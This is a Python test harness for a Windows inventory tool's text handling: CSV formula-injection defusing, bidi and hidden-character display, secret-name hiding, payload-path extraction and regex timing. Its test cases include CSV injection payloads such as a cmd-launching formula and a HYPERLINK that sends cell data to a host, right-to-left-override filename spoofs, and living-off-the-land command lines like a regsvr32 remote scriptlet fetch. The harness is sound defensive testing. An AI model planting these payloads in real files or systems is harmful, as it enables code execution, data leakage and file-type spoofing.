#!/usr/bin/env python3
"""
Text harness: what Palisade does with text it did not write.

Names, command lines and registry data come from the system (a standard user picks the name and the data of
an HKCU Run value), and change files, snapshots and profiles come from other people. That text reaches a grid,
a report, a spreadsheet, the log and the pattern rules. This harness checks the functions in between:

  ConvertTo-PlVisibleText   control characters, zero-width characters and text direction controls written out
  ConvertTo-PlCsvCell       cells a spreadsheet would run as a formula made inert (OWASP CSV Injection, CWE-1236)
  Export-PlCsv              one row format: every cell quoted, quotes doubled
  Test-PlSecretName         values named like secrets are listed as set, numbers named like them are not hidden
  Find-PlByKey              a key copied from a list (hidden characters written out) names one setting or none
  the bidi rule             text direction controls in a name, path or command line (ATT&CK T1036.002)
  the payload pattern       bounded path lengths find the same payloads as the unbounded pattern of 1.3.1
  the rule patterns         no pattern needs more than quadratic time, and every one is fast on 2,048 characters

The patterns and character lists are read from src/*.ps1 and gen/rules.json, not copied here, so what is tested
is what ships; the functions around them are ports. Invariants run over generated text, wrong variants of
each port must be caught, and tests/text_corpus.json is written for tests/Text.Tests.ps1 to replay against the
real functions.

    python3 tests/text_harness.py            run, exit 1 on any problem
    python3 tests/text_harness.py --corpus   also write tests/text_corpus.json
"""
import csv
import io
import json
import pathlib
import random
import re
import subprocess
import sys
import time

ROOT = pathlib.Path(__file__).resolve().parent.parent
CORE = (ROOT / 'src' / '10_core.ps1').read_text(encoding='ascii')
INV = (ROOT / 'src' / '60_inventory.ps1').read_text(encoding='ascii')
RULES = json.loads((ROOT / 'gen' / 'rules.json').read_text(encoding='ascii'))
PROBLEMS = []


def problem(msg):
    PROBLEMS.append(msg)


# ------------------------------------------------------------------ read what ships
def ps_regex(name, src=CORE):
    """The pattern text of $script:<name> = New-Object ...Regex('<pattern>', ...)."""
    m = re.search(r"\$script:" + name + r"\s*=\s*New-Object System\.Text\.RegularExpressions\.Regex\('((?:[^']|'')*)'", src)
    if not m:
        raise SystemExit('pattern %s not found in the source' % name)
    return m.group(1).replace("''", "'")


def ps_codes(name):
    """The integers of $script:<name> = @(a..b) + @(c, d) + ..."""
    m = re.search(r'(?m)^\$script:' + name + r'\s*=\s*(.+)$', CORE)
    if not m:
        raise SystemExit('list %s not found in the source' % name)
    out = []
    for part in re.findall(r'@\(([^)]*)\)', m.group(1)):
        for item in part.split(','):
            item = item.strip()
            if '..' in item:
                a, b = item.split('..')
                out.extend(range(int(a, 0), int(b, 0) + 1))
            elif item:
                out.append(int(item, 0))
    return out


HIDDEN = ps_codes('PlHiddenCodes')
LINES = ps_codes('PlLineCodes')
HIDDEN_TEXT_RE = re.compile(ps_regex('PlHiddenTextRe'))
HIDDEN_LINE_RE = re.compile(ps_regex('PlHiddenLineRe'))
CSV_FORMULA_RE = re.compile(ps_regex('PlCsvFormulaRe'))
CSV_NUMBER_RE = re.compile(ps_regex('PlCsvNumberRe'))
_m = re.search(r"-match '(\(\?i\)passw[^']*)'", INV)
SECRET_RE = re.compile(_m.group(1))
_e = re.search(r"\$ext = '([^']+)'", INV)
_p = re.search(r"\$pattern = '([^']*)' \+ \$ext \+ '([^']*)' \+ \$ext \+ '([^']*)'", INV)
PAYLOAD_RE = re.compile(_p.group(1) + _e.group(1) + _p.group(2) + _e.group(1) + _p.group(3))
# The pattern 1.3.1 shipped: the same with unbounded runs.
PAYLOAD_OLD_RE = re.compile(r'(?i)"([^"]+\.(?:' + _e.group(1) + r'))"|((?:[a-z]:\\|\\\\)[^\s,"]+\.(?:' + _e.group(1) + r'))(?=[\s,"]|$)')
BIDI_RE = re.compile(RULES['bidi']['re'])
MAX_COMMAND = int(re.search(r'\$script:PlMaxCommandText = (\d+)', INV).group(1))
SHORT_COMMAND = int(re.search(r'\$script:PlShortCommandText = (\d+)', INV).group(1))


# ------------------------------------------------------------------ ports
def visible(text, keep_lines=False, variant=''):
    """Port of ConvertTo-PlVisibleText."""
    if not text:
        return text
    codes = list(HIDDEN) if keep_lines else list(HIDDEN) + list(LINES)
    if variant == 'forget-bidi':
        codes = [c for c in codes if not 0x202A <= c <= 0x202E]
    if variant == 'lines-always-kept':
        codes = list(HIDDEN)
    t = text
    for c in codes:
        ch = chr(c)
        if ch in t:
            t = t.replace(ch, '<U+%04X>' % c)
    return t


def csv_cell(value, variant=''):
    """Port of ConvertTo-PlCsvCell. Lists become text; other non-text values are returned as they are."""
    if value is None:
        return value
    if not isinstance(value, str):
        if isinstance(value, list):
            value = ', '.join(str(x) for x in value)
        else:
            return value
    if value == '':
        return value
    t = visible(value, keep_lines=True)
    formula = CSV_FORMULA_RE.search(t) is not None
    if variant == 'no-leading-blanks':
        formula = t[:1] in '=+-@\t\r\n'
    if variant == 'forget-minus':
        formula = formula and t.lstrip()[:1] != '-'
    number = CSV_NUMBER_RE.search(t) is not None
    if variant == 'number-prefix-only':
        number = re.match(r'[ \u00a0]*[+\-]?[0-9]', t) is not None
    if formula and not number:
        return "'" + t
    return t


def csv_text(v):
    """How ConvertTo-Csv writes a value: text as it is, True/False, numbers in invariant form, nothing for $null."""
    if v is None:
        return None
    if isinstance(v, bool):
        return 'True' if v else 'False'
    return str(v)


def csv_line(cells, variant=''):
    """Port of one data row as Export-PlCsv writes it: every cell quoted, quotes doubled, nothing for $null."""
    out = []
    for c in cells:
        s = csv_text(csv_cell(c))
        if s is None:
            out.append('')
        elif variant == 'quotes-not-doubled':
            out.append('"' + s + '"')
        else:
            out.append('"' + s.replace('"', '""') + '"')
    return ','.join(out)


def secret_name(name, typ='String'):
    """Port of Test-PlSecretName."""
    if typ in ('DWord', 'QWord'):
        return False
    return SECRET_RE.search(name or '') is not None


def find_by_key(keys, text, variant=''):
    """Port of Find-PlByKey over a list of keys: the keys with exactly that text, or the keys shown that way; []
    when the text could mean two different keys."""
    exact = [k for k in keys if k is not None and k.lower() == text.lower()]
    if not text or '<u+' not in text.lower():
        return exact
    shown = [k for k in keys if k is not None and k.lower() != text.lower() and visible(k).lower() == text.lower()]
    if not shown:
        return exact
    if variant == 'exact-wins':
        return exact or shown
    if variant == 'first-of-many':
        return shown[:1]
    if exact or len({k.upper() for k in shown}) != 1:
        return []
    return shown


def limit_text(text, mx):
    """Port of Limit-PlText."""
    if text is None or len(text) <= mx:
        return text
    return text[:mx] + ' ... [{:,} more characters]'.format(len(text) - mx)


def payload(cmd, lolbins, regex=PAYLOAD_RE):
    """Port of the search loop of Get-PlPayloadPath (without environment expansion)."""
    if not cmd:
        return ''
    text = cmd[:MAX_COMMAND]
    for m in regex.finditer(text):
        v = m.group(1) if m.group(1) is not None else m.group(2)
        name = v.replace('/', '\\').rsplit('\\', 1)[-1].lower()
        if name in lolbins:
            continue
        return v
    return ''


# ------------------------------------------------------------------ generated text
TRIGGERS = '=+-@\uff1d\uff0b\uff0d\uff20'
BLANKS = ' \u00a0\u1680' + ''.join(chr(c) for c in range(0x2000, 0x200B)) + '\u202f\u205f\u3000'
ALPHABET = ['a', 'B', '7', ' ', '=', '+', '-', '@', '"', "'", ',', ';', '\\', '.', '|', '!', '\t', '\r', '\n', '\u00a0', '\u202e', '\u202d', '\u2066',
            '\u200b', '\ufeff', '\x00', '\x1b', '\x7f', '\u0085', '\u2028', '\uff1d', '\uff0d', '\u3000', '\u200e', '\u00e9', '\u4e2d', '0', '1', '<', '>', 'U',
            '\u3164', '\u2063', '\u206f', '\ufffa', '\u200d', '\ufe0f']
SAMPLES = [
    '', 'plain', 'C:\\Program Files\\App\\app.exe /run', '-1', '+1', '-1.5', '1,5', ' -42 ', '-', '--', '=', '=1+2', '=1+2";=1+2', '=1+2\'" ;,=1+2',
    "=cmd|' /C calc'!A0", '+cmd|\' /C calc\'!A0', '-2+3+cmd|\' /C calc\'!A0', '@SUM(1+1)*cmd|\' /C calc\'!A0', '=HYPERLINK("http://x/?"&A1,"click")',
    ' =1+1', '\t=1+1', '\r=1+1', '\n=1+1', '\u00a0=1+1', '\u3000=1+1', '\uff1d1+1', '\uff0b1', '\uff0d1', '\uff20x', '-ExecutionPolicy Bypass -File x.ps1',
    '@{a=1}', '+49 30 1234', '-1e5', '0x10', 'S-1-5-18', 'photo_high_re\u202egnp.js', 'March 25 \u202excod.scr', 'a\r\nSigner: Microsoft Corporation',
    'line1\nline2\tcell', 'null\x00byte', '\x1b[2J\x1b[31mred', 'zero\u200bwidth', '\ufeffbom', 'isolate\u2067x\u2069', 'he said "hi"', '"quoted"',
    'a,b;c', 'trailing\n', '-1\n', 'tab\there', '\u05e9\u05dc\u05d5\u05dd.exe', 'caf\u00e9.exe', 'mark\u200fname', '<U+202E>literal', 'x' * 300,
    'svchost\u3164.exe', '\u3164', 'a\u2063b\u2062c', 'old\u206aformat\u206f', 'note\ufff9a\ufffab\ufffb', 'half\uffa0width', 'joined\u200d\u200cname', 'heart\u2764\ufe0f.txt',
]


def generate(rnd, n):
    out = list(SAMPLES)
    while len(out) < n:
        k = rnd.randint(1, 12)
        out.append(''.join(rnd.choice(ALPHABET) for _ in range(k)))
    return out


def is_formula_leading(t):
    """Independent of the shipped pattern: what a spreadsheet may take for a formula."""
    if not t:
        return False
    if t[0] in '\t\r\n':
        return True
    s = t.lstrip(BLANKS)
    return bool(s) and s[0] in TRIGGERS


def is_plain_number(t):
    s = t.strip(' \u00a0')
    if s.endswith('\n'):
        s = s[:-1]
    if s[:1] in '+-':
        s = s[1:]
    parts = re.split('[.,]', s)
    return 1 <= len(parts) <= 2 and all(p.isascii() and p.isdigit() for p in parts)


# ------------------------------------------------------------------ invariants
def check_visible(texts, variant=''):
    bad = []
    hidden, lines = set(HIDDEN), set(LINES)
    for t in texts:
        for keep in (False, True):
            v = visible(t, keep, variant)
            banned = hidden if keep else hidden | lines
            if any(ord(c) in banned for c in v or ''):
                bad.append('T1 a hidden character survives in %r (keep lines: %s)' % (v[:40], keep))
            if visible(v, keep, variant) != v:
                bad.append('T2 not idempotent for %r' % t[:40])
            if not any(ord(c) in banned for c in t) and v != t:
                bad.append('T3 clean text %r was changed' % t[:40])
            if keep and [c for c in v if c in '\t\r\n'] != [c for c in t if c in '\t\r\n']:
                bad.append('T4 tabs or line breaks were not kept in %r' % t[:40])
            if v and len(v) > 8 * len(t):
                bad.append('T5 grows more than eightfold')
    return bad


def check_lists_match_patterns():
    bad = []
    hidden, lines = set(HIDDEN), set(LINES)
    for c in range(0x10000):
        if 0xD800 <= c <= 0xDFFF:
            continue
        ch = chr(c)
        if (HIDDEN_TEXT_RE.search(ch) is not None) != (c in hidden):
            bad.append('T6 U+%04X: PlHiddenTextRe and PlHiddenCodes disagree' % c)
        if (HIDDEN_LINE_RE.search(ch) is not None) != (c in hidden or c in lines):
            bad.append('T6 U+%04X: PlHiddenLineRe and PlHiddenCodes + PlLineCodes disagree' % c)
    # What must be on the list, whatever else is: the characters the reasons for it name.
    for c in (0x00, 0x1B, 0x7F, 0x85, 0x200B, 0x2028, 0x2029, 0x202A, 0x202B, 0x202C, 0x202D, 0x202E, 0x2060, 0x2061, 0x2064, 0x2066, 0x2067, 0x2068,
              0x2069, 0x206A, 0x206F, 0x3164, 0xFEFF, 0xFFA0, 0xFFF9, 0xFFFB):
        if c not in hidden:
            bad.append('T6 U+%04X is not written out' % c)
    # Ordinary text, and what ordinary text in some scripts needs: joiners (Persian, Indic scripts, emoji), the
    # direction marks of right-to-left scripts, the soft hyphen, a variation selector, conjoining Hangul fillers,
    # the Mongolian vowel separator, the combining grapheme joiner, and the blanks French punctuation uses.
    for c in (0x20, 0x41, 0xE9, 0x4E2D, 0x200C, 0x200D, 0x200E, 0x200F, 0xAD, 0x061C, 0x034F, 0x115F, 0x1160, 0x180E, 0xFE0F, 0xA0, 0x202F, 0x3000, 0xFFFC, 0xFFFD):
        if c in hidden or c in lines:
            bad.append('T6 U+%04X is ordinary text (or something ordinary text in some scripts needs) and must stay' % c)
    return bad


def check_csv(texts, variant=''):
    bad = []
    for t in texts:
        c = csv_cell(t, variant)
        shown = visible(t, True)
        if is_formula_leading(shown) and not is_plain_number(shown):
            if c != "'" + shown:
                bad.append('C1 %r stays a formula: %r' % (t[:40], (c or '')[:40]))
        elif c != shown:
            bad.append('C2 %r is not a formula and was changed to %r' % (t[:40], (c or '')[:40]))
        if isinstance(c, str) and c and is_formula_leading(c) and not is_plain_number(c):
            bad.append('C3 the cell written for %r can still start a formula' % t[:40])
    for v in (None, 5, -5, True, False, 2.5):
        if csv_cell(v, variant) is not v and csv_cell(v, variant) != v:
            bad.append('C4 a %s value was changed' % type(v).__name__)
    if csv_cell(['=a', 'b'], variant) != "'=a, b":
        bad.append('C4 a list is joined and then treated as text')
    return bad


def check_csv_rows(texts, variant=''):
    """A row written by the port parses back, with a standard CSV reader, to the cells that were meant."""
    bad = []
    rnd = random.Random(11)
    for _ in range(400):
        cells = [rnd.choice(texts + [None, 3, True]) for _ in range(rnd.randint(1, 6))]
        line = csv_line(cells, variant)
        want = [('' if c is None else csv_text(csv_cell(c))) for c in cells]
        try:
            got = next(csv.reader(io.StringIO(line + '\r\n', newline='')))
        except Exception as e:  # noqa: BLE001
            bad.append('C5 row does not parse: %s' % e)
            continue
        if got != want:
            bad.append('C5 a row with %d cells reads back as %d cells or other text' % (len(want), len(got)))
    return bad


def check_secret():
    bad = []
    hide = [('DefaultPassword', 'String'), ('ProxyPassword', 'ExpandString'), ('EnrollmentToken', 'String'), ('ApiKey', 'String'), ('API_KEY', 'String'),
            ('ClientSecret', 'String'), ('ConnectionString', 'String'), ('PSK', 'String'), ('SharedKey', 'Binary'), ('PrivateKey', 'Binary'),
            ('UserPwd', 'String'), ('Credentials', 'MultiString')]
    show = [('fPromptForPassword', 'DWord'), ('DisablePasswordReveal', 'DWord'), ('LocalAccountTokenFilterPolicy', 'DWord'), ('MaximumPasswordAge', 'DWord'),
            ('AllowDefaultCredentials', 'DWord'), ('NoDriveTypeAutoRun', 'DWord'), ('WUServer', 'String'), ('ProxyServer', 'String'), ('EnableLUA', 'DWord'),
            ('Keyboard', 'String'), ('PasswordExpiryWarning', 'QWord')]
    for n, t in hide:
        if not secret_name(n, t):
            bad.append('S1 %s (%s) holds a secret and would be shown' % (n, t))
    for n, t in show:
        if secret_name(n, t):
            bad.append('S1 %s (%s) is a setting, not a secret, and would be hidden' % (n, t))
    return bad


def check_shown_key(variant=''):
    bad = []
    rlo, lit = 'REGISTRY|HKCU\\...\\RUN|A\u202eB', 'REGISTRY|HKCU\\...\\RUN|A<U+202E>B'
    plain = 'SERVICE|SPOOLER'
    shown = visible(rlo)
    if find_by_key([rlo, plain], shown, variant) != [rlo]:
        bad.append('K1 a key copied from a list does not find its setting')
    if find_by_key([rlo, rlo, plain], shown, variant) != [rlo, rlo]:
        bad.append('K1 two rows of the same key are both returned')
    if find_by_key([rlo, lit], shown, variant) != []:
        bad.append('K2 two different keys are shown alike, one of them letter for letter: neither may be picked')
    if find_by_key([lit, plain], lit, variant) != [lit]:
        bad.append('K2 a key that holds the letters <U+202E> and has no look-alike is found as it is')
    if find_by_key([plain, rlo], plain, variant) != [plain] or find_by_key([plain, rlo], plain.lower(), variant) != [plain]:
        bad.append('K3 an ordinary key is matched as it is, whatever its case')
    if find_by_key([rlo], shown.lower(), variant) != [rlo]:
        bad.append('K4 matching ignores case, like keys do')
    if find_by_key([rlo], '', variant) != [] or find_by_key([rlo, plain], 'SERVICE|NOPE', variant) != []:
        bad.append('K5 empty or unknown text matches nothing')
    if find_by_key([rlo, plain], rlo, variant) != [rlo]:
        bad.append('K6 the key with the character itself, typed as it is, is found')
    return bad


BIDI_CASES = [
    ('C:\\Users\\bob\\AppData\\Roaming\\photo_high_re\u202egnp.js', True, 'ATT&CK T1036.002 example: displays as photo_high_resj.png'),
    ('March 25 \u202excod.scr', True, 'ATT&CK T1036.002 example: displays as March 25 rcs.docx'),
    ('"C:\\Users\\Public\\invoice\u202efdp.exe" /q', True, 'override inside a quoted command line'),
    ('wscript.exe C:\\ProgramData\\rep\u202dort.vbs', True, 'left-to-right override U+202D'),
    ('name\u202bx', True, 'right-to-left embedding U+202B'),
    ('name\u202ax\u202c', True, 'left-to-right embedding with pop'),
    ('doc\u2067x\u2069.exe', True, 'right-to-left isolate U+2067 with pop isolate'),
    ('doc\u2066x.exe', True, 'left-to-right isolate'),
    ('doc\u2068x.exe', True, 'first strong isolate'),
    ('C:\\Windows\\System32\\svchost.exe -k netsvcs', False, 'ordinary command line'),
    ('C:\\Users\\dana\\\u05de\u05e1\u05de\u05db\u05d9\u05dd\\app.exe', False, 'Hebrew folder name, no controls'),
    ('C:\\Users\\omar\\\u0645\u0644\u0641.exe', False, 'Arabic file name, no controls'),
    ('report\u200f.docx', False, 'right-to-left mark U+200F: used in ordinary names, reverses nothing'),
    ('report\u200e.docx', False, 'left-to-right mark U+200E'),
    ('zero\u200bwidth.exe', False, 'zero width space: written out when shown, not a direction control'),
    ('<U+202E>gnp.js', False, 'the nine letters, not the character'),
    ('caf\u00e9\\\u4e2d\u6587.exe', False, 'accented and CJK names'),
]


def check_bidi(regex=BIDI_RE):
    bad = []
    for text, want, why in BIDI_CASES:
        if (regex.search(text) is not None) != want:
            bad.append('B1 %s: expected %s' % (why, want))
    return bad


LOLBINS = set(RULES['lolbins'])
PAYLOAD_CASES = [
    'rundll32.exe C:\\Users\\Public\\evil.dll,Start', 'rundll32.exe "C:\\Program Files\\App\\lib.dll",Entry 1', 'regsvr32 /s /u /i:http://x/y.sct scrobj.dll',
    'wscript.exe //B "C:\\Users\\a\\AppData\\Roaming\\up date.vbs"', 'powershell.exe -ep bypass -File C:\\ProgramData\\run.ps1 -x 1', 'cmd.exe /c C:\\Windows\\Temp\\a.bat',
    'mshta.exe C:\\Users\\Public\\x.hta', 'cmd.exe /c start "" "C:\\Windows\\System32\\cmd.exe" /c \\\\srv\\share\\tool.exe -q', 'msiexec /i \\\\fileserver\\apps\\setup.msi /qn',
    'rundll32.exe shell32.dll,Control_RunDLL C:\\Users\\Public\\panel.cpl', 'cscript.exe C:\\scripts\\a.js,b', 'powershell -c "& \'C:\\x y\\z.ps1\'"',
    'cmd /c echo no payload here', 'rundll32.exe', '', 'cmd.exe /c C:\\a.exe.config', 'cmd.exe /c "C:\\dir with.exe\\notes.txt"', 'wscript C:\\a\\b.vbs C:\\c\\d.js',
    'cmd.exe /c C:\\Windows\\System32\\cmd.exe /c C:\\Windows\\System32\\wscript.exe C:\\p\\q.wsf',
]


def check_payload():
    bad = []
    rnd = random.Random(5)
    parts = ['C:\\', '\\\\srv\\', 'Users\\', 'Public\\', 'a', 'b b', '.dll', '.exe', '.ps1', '.vbs', ' ', ',', '"', 'rundll32.exe ', 'cmd.exe /c ', '-x ', 'evil', '\\', '.txt', '.config']
    cases = list(PAYLOAD_CASES)
    for _ in range(3000):
        cases.append(''.join(rnd.choice(parts) for _ in range(rnd.randint(1, 14))))
    for c in cases:
        if payload(c, LOLBINS, PAYLOAD_RE) != payload(c, LOLBINS, PAYLOAD_OLD_RE):
            bad.append('P1 the bounded pattern finds %r in %r, the 1.3.1 pattern found %r' % (payload(c, LOLBINS, PAYLOAD_RE), c[:60], payload(c, LOLBINS, PAYLOAD_OLD_RE)))
    found = sum(1 for c in cases if payload(c, LOLBINS, PAYLOAD_RE))
    if found < 300:
        bad.append('P1 only %d of %d generated command lines have a payload: the comparison says too little' % (found, len(cases)))
    # A path longer than the bound is not found whole; that is the price, and it is stated.
    long_path = 'C:\\' + 'd' * 1100 + '\\x.dll'
    if payload('rundll32.exe ' + long_path + ',E', LOLBINS) == long_path:
        bad.append('P2 the bound of 1,024 characters is not in the pattern')
    return bad, cases[:len(PAYLOAD_CASES)]


# ------------------------------------------------------------------ time needed by the patterns
def all_patterns():
    pats = [('bidi', RULES['bidi']['re'])]
    for r in RULES['argRules']:
        pats.append(('arg ' + r['id'], r['re']))
        if r.get('ctx'):
            pats.append(('ctx ' + r['id'], r['ctx']))
    for r in RULES['pathRules']:
        pats.append(('path ' + r['cls'], r['re']))
    for r in RULES['rmm']:
        pats.append(('rmm ' + r['name'], r['re']))
    for p in RULES['policyWeak']:
        pats.append(('policy key', p['keyRe']))
        if p.get('nameRe'):
            pats.append(('policy name', p['nameRe']))
    for a in RULES['invAllow']:
        pats.append(('allow path', a['pathRe']))
        pats.append(('allow name', a['nameRe']))
    for w in RULES['wmiBenign']:
        if w.get('cmdRe'):
            pats.append(('wmi benign', w['cmdRe']))
    for k in ('hostsVendorRe', 'rootCaBadRe', 'rootCaInspectRe', 'defaultSharesRe'):
        pats.append((k, RULES[k]))
    pats.append(('payload', PAYLOAD_RE.pattern))
    pats.append(('secret name', SECRET_RE.pattern))
    pats.append(('csv formula', CSV_FORMULA_RE.pattern))
    pats.append(('csv number', CSV_NUMBER_RE.pattern))
    return pats


TIMING_CHILD = r'''
import json, re, sys, time
job = json.load(sys.stdin)
out = []
for name, pat in job['patterns']:
    rx = re.compile(pat)
    worst = (0.0, 0.0, '')
    for seed in job['seeds']:
        # As it is, and with an end that nothing matches: a pattern that only gets slow when it fails needs that.
        for tail in ('', '!', '\n!'):
            times = []
            for n in (job['small'], job['large']):
                text = (seed * (n // len(seed) + 1))[:n] + tail
                t0 = time.perf_counter()
                rx.search(text)
                times.append(time.perf_counter() - t0)
            if times[1] > worst[1]:
                worst = (times[0], times[1], seed + tail)
    out.append([name, worst[0], worst[1], worst[2]])
    sys.stdout.write(json.dumps(out[-1]) + '\n')
    sys.stdout.flush()
'''


def timing_seeds():
    """Text made to keep a pattern busy: the start of something a rule looks for, repeated, never finished."""
    corpus = json.loads((ROOT / 'tests' / 'corpus.json').read_text(encoding='ascii'))
    seeds = {'a', ' ', '\\', '"', '\\\\', 'c:\\', 'a.exe', '.exe ', 'x ', '%a:~1', '-e ', 'http://1.1.1.1/', '=', '\t', 'A1', '/i:', ', ', '.dll,', '<Password'}
    for r in RULES['argRules']:
        rx = re.compile(r['re'])
        for c in corpus['commands']:
            m = rx.search(c['cmd'])
            if not m or m.end() - m.start() < 4:
                continue
            hit = m.group(0)
            # The first half of a hit, and its first word: starts that never reach the end of the pattern.
            seeds.add(hit[:max(2, len(hit) // 2)] + ' ')
            seeds.add(hit.split(' ')[0] + ' ')
            break
    return sorted(s for s in seeds if s)


def check_timing(patterns=None, timeout=240, small=None, seeds=None):
    bad = []
    small = small or SHORT_COMMAND
    job = {'patterns': patterns or all_patterns(), 'seeds': seeds or timing_seeds(), 'small': small, 'large': 4 * small}
    try:
        r = subprocess.run([sys.executable, '-c', TIMING_CHILD], input=json.dumps(job), capture_output=True, text=True, timeout=timeout)
        lines = r.stdout.strip().splitlines()
    except subprocess.TimeoutExpired as e:
        lines = (e.stdout or b'').decode('ascii', 'replace').strip().splitlines() if isinstance(e.stdout, bytes) else (e.stdout or '').strip().splitlines()
        done = len(lines)
        stuck = job['patterns'][done][0] if done < len(job['patterns']) else '?'
        return ['R1 pattern "%s" did not finish in time on %d characters: more than quadratic' % (stuck, job['large'])], 0.0, ''
    if len(lines) != len(job['patterns']):
        return ['R1 the timing run ended early: %s' % r.stderr.strip()[-200:]], 0.0, ''
    slowest = (0.0, '')
    for line in lines:
        name, t_small, t_large, seed = json.loads(line)
        if t_large > slowest[0]:
            slowest = (t_large, name)
        # On the short text every rule must be quick: that is what the scan falls back to when it is under attack.
        if t_small > 0.25:
            bad.append('R2 pattern "%s" needs %.2f s on %d characters of %r' % (name, t_small, job['small'], seed[:20]))
        # Four times the text may cost sixteen times the time (quadratic), not more. Small times are noise.
        if t_large > 0.2 and t_small > 0 and t_large / t_small > 40:
            bad.append('R1 pattern "%s" grows faster than quadratic on %r: %.3f s -> %.3f s for four times the text' % (name, seed[:20], t_small, t_large))
        if t_large > 10:
            bad.append('R1 pattern "%s" needs %.1f s on %d characters of %r' % (name, t_large, job['large'], seed[:20]))
    return bad, slowest[0], slowest[1]


# ------------------------------------------------------------------ corpus for Pester
def make_corpus(texts):
    rnd = random.Random(3)
    sample = list(SAMPLES) + rnd.sample(texts[len(SAMPLES):], 120)
    doc = {
        'about': 'Text cases with the results the ports in tests/text_harness.py give. Written by that script; replayed by tests/Text.Tests.ps1 against the real functions.',
        'visible': [{'text': t, 'line': visible(t, False), 'lines': visible(t, True)} for t in sample],
        'csv': [{'value': t, 'cell': csv_cell(t)} for t in sample],
        'csvRows': [],
        'secret': [],
        'bidi': [{'text': t, 'expect': w, 'why': why} for t, w, why in BIDI_CASES],
        'payload': [{'cmd': c, 'expect': payload(c, LOLBINS)} for c in PAYLOAD_CASES],
        'limit': [{'text': t, 'max': m, 'expect': limit_text(t, m)} for t in ('', 'abc', 'x' * 10, 'x' * 2049) for m in (3, 10, 2048)],
        'keyText': [],
    }
    for _ in range(40):
        cells = [rnd.choice(sample) for _ in range(rnd.randint(2, 5))]
        doc['csvRows'].append({'cells': cells, 'safe': [csv_cell(c) for c in cells]})
    for n, t in [('DefaultPassword', 'String'), ('EnrollmentToken', 'String'), ('SharedKey', 'Binary'), ('ApiKey', 'String'), ('fPromptForPassword', 'DWord'),
                 ('LocalAccountTokenFilterPolicy', 'DWord'), ('DisablePasswordReveal', 'DWord'), ('WUServer', 'String'), ('PasswordExpiryWarning', 'QWord'), ('Credentials', 'MultiString')]:
        doc['secret'].append({'name': n, 'type': t, 'expect': secret_name(n, t)})
    rlo, lit, plain = 'REGISTRY|HKCU\\SOFTWARE\\MICROSOFT\\WINDOWS\\CURRENTVERSION\\RUN|A\u202eB', 'REGISTRY|HKCU\\SOFTWARE\\MICROSOFT\\WINDOWS\\CURRENTVERSION\\RUN|A<U+202E>B', 'SERVICE|SPOOLER'
    for keys, text in [([rlo, plain], visible(rlo)), ([rlo, rlo, plain], visible(rlo)), ([rlo, lit], visible(rlo)), ([lit, plain], lit), ([plain], plain.lower()),
                       ([rlo], visible(rlo).lower()), ([rlo, plain], 'SERVICE|NOPE'), ([rlo, plain], rlo), ([rlo, plain], 'SERVICE|<U+0041>')]:
        doc['keyText'].append({'keys': keys, 'text': text, 'expect': find_by_key(keys, text)})
    out = ROOT / 'tests' / 'text_corpus.json'
    out.write_bytes((json.dumps(doc, indent=1, ensure_ascii=True) + '\n').encode('ascii'))
    return out, sum(len(v) for v in doc.values() if isinstance(v, list))


def main():
    t0 = time.time()
    rnd = random.Random(1302)
    texts = generate(rnd, 6000)
    for bad in (check_visible(texts), check_lists_match_patterns(), check_csv(texts), check_csv_rows(texts), check_secret(), check_shown_key(), check_bidi()):
        for b in bad[:5]:
            problem(b)
        if len(bad) > 5:
            problem('... and %d more of that kind' % (len(bad) - 5))
    pbad, _ = check_payload()
    for b in pbad[:5]:
        problem(b)
    tbad, slow_s, slow_name = check_timing()
    for b in tbad[:8]:
        problem(b)
    # Wrong variants: each is a mistake the invariants are there to catch.
    wrong = [
        ('visible: forgets the direction controls', lambda: check_visible(texts, 'forget-bidi')),
        ('visible: keeps line breaks in names too', lambda: check_visible(texts, 'lines-always-kept')),
        ('csv: ignores blanks before the sign', lambda: check_csv(texts, 'no-leading-blanks')),
        ('csv: forgets the minus sign', lambda: check_csv(texts, 'forget-minus')),
        ('csv: anything that starts like a number is a number', lambda: check_csv(texts, 'number-prefix-only')),
        ('csv: quotes not doubled', lambda: check_csv_rows(texts, 'quotes-not-doubled')),
        ('key text: an exact match hides a look-alike', lambda: check_shown_key('exact-wins')),
        ('bidi: only the right-to-left override', lambda: check_bidi(re.compile('\u202e'))),
        ('bidi: every format character', lambda: check_bidi(re.compile('[\u200b-\u200f\u202a-\u202e\u2066-\u2069]'))),
        # The timing check itself: a pattern with nested repetition (exponential) and one with three nested
        # scans (cubic) must both be reported.
        ('timing: nested repetition', lambda: check_timing([('nested', r'(a+)+$')], timeout=4, small=64, seeds=['a'])[0]),
        ('timing: cubic', lambda: check_timing([('cubic', r'a.*a.*a.*!$')], timeout=60, small=200, seeds=['a'])[0]),
    ]
    caught = 0
    for name, fn in wrong:
        if fn():
            caught += 1
        else:
            problem('a wrong variant was not caught: ' + name)
    wrote = ''
    if '--corpus' in sys.argv:
        out, n = make_corpus(texts)
        wrote = '; corpus: %d cases -> %s (%d bytes)' % (n, out.name, out.stat().st_size)
    for p in PROBLEMS:
        print('PROBLEM ' + p)
    print('text harness: %d texts, %d characters checked against the lists, %d patterns timed on %d and %d characters (slowest %.2f s: %s), %d of %d wrong variants caught%s' % (
        len(texts), 0x10000 - 0x800, len(all_patterns()), SHORT_COMMAND, 4 * SHORT_COMMAND, slow_s, slow_name, caught, len(wrong), wrote))
    print('%d problem(s) in %.1fs' % (len(PROBLEMS), time.time() - t0))
    sys.exit(1 if PROBLEMS else 0)


if __name__ == '__main__':
    main()
